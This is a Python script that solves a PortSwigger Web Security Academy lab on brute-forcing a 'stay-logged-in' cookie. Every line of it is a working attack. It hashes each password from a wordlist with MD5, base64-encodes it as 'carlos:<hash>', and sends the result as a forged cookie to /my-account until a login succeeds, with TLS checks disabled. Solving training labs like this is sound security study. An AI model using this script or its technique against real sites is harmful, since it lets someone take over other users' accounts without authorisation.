# python authentication_solution_10.py -t https://0a75001503e9604d80b6b24e00f0007e.web-security-academy.net/ -P credentials\passwords.txt --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time
import base64
import hashlib


class AuthenticationExploit:
    def __init__(self, target_url, passwords_wordlist, proxy=None):
        self.url = target_url.rstrip('/')
        self.passwords_wordlist = passwords_wordlist
        
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
    
    def open_file(self, path):
        try:
            with open(path, "r") as file:
                return [line.strip() for line in file.readlines()]
        except FileNotFoundError:
            print(f"[-] Không tìm thấy file: {path}")
            
    def get_my_account(self, cookies, follow_redirects=False):
        my_account_url = f"{self.url}/my-account"
        res = self.session.get(my_account_url, cookies=cookies, follow_redirects=follow_redirects)
        return res
            
    def exploit(self, follow_redirects=False):
        file_passwords = self.open_file(self.passwords_wordlist)
        
        for password in file_passwords:
            
            password_hash = hashlib.md5(password.encode()).hexdigest()
            cookie_value = f"carlos:{password_hash}"
            cookie_b64 = base64.b64encode(cookie_value.encode()).decode()
            
            cookies = {"stay-logged-in": cookie_b64}
            res = self.get_my_account(cookies=cookies, follow_redirects=follow_redirects)
            
            if res.status_code == 200:
                print(f"[-] DEBUG: {cookies}")
                return cookies
            

def main():
    parser = argparse.ArgumentParser(description="Lab: Brute-forcing a stay-logged-in cookie")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-P", "--passwords", required=True, help="Password wordlist")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = AuthenticationExploit(args.target, args.passwords, args.proxy)
    cookies = exploit_bot.exploit()
    res = exploit_bot.get_my_account(cookies=cookies, follow_redirects=True)
    if 'Log out' in res.text:
        print(f"[*] Solved lab!")

if __name__ == "__main__":
    main()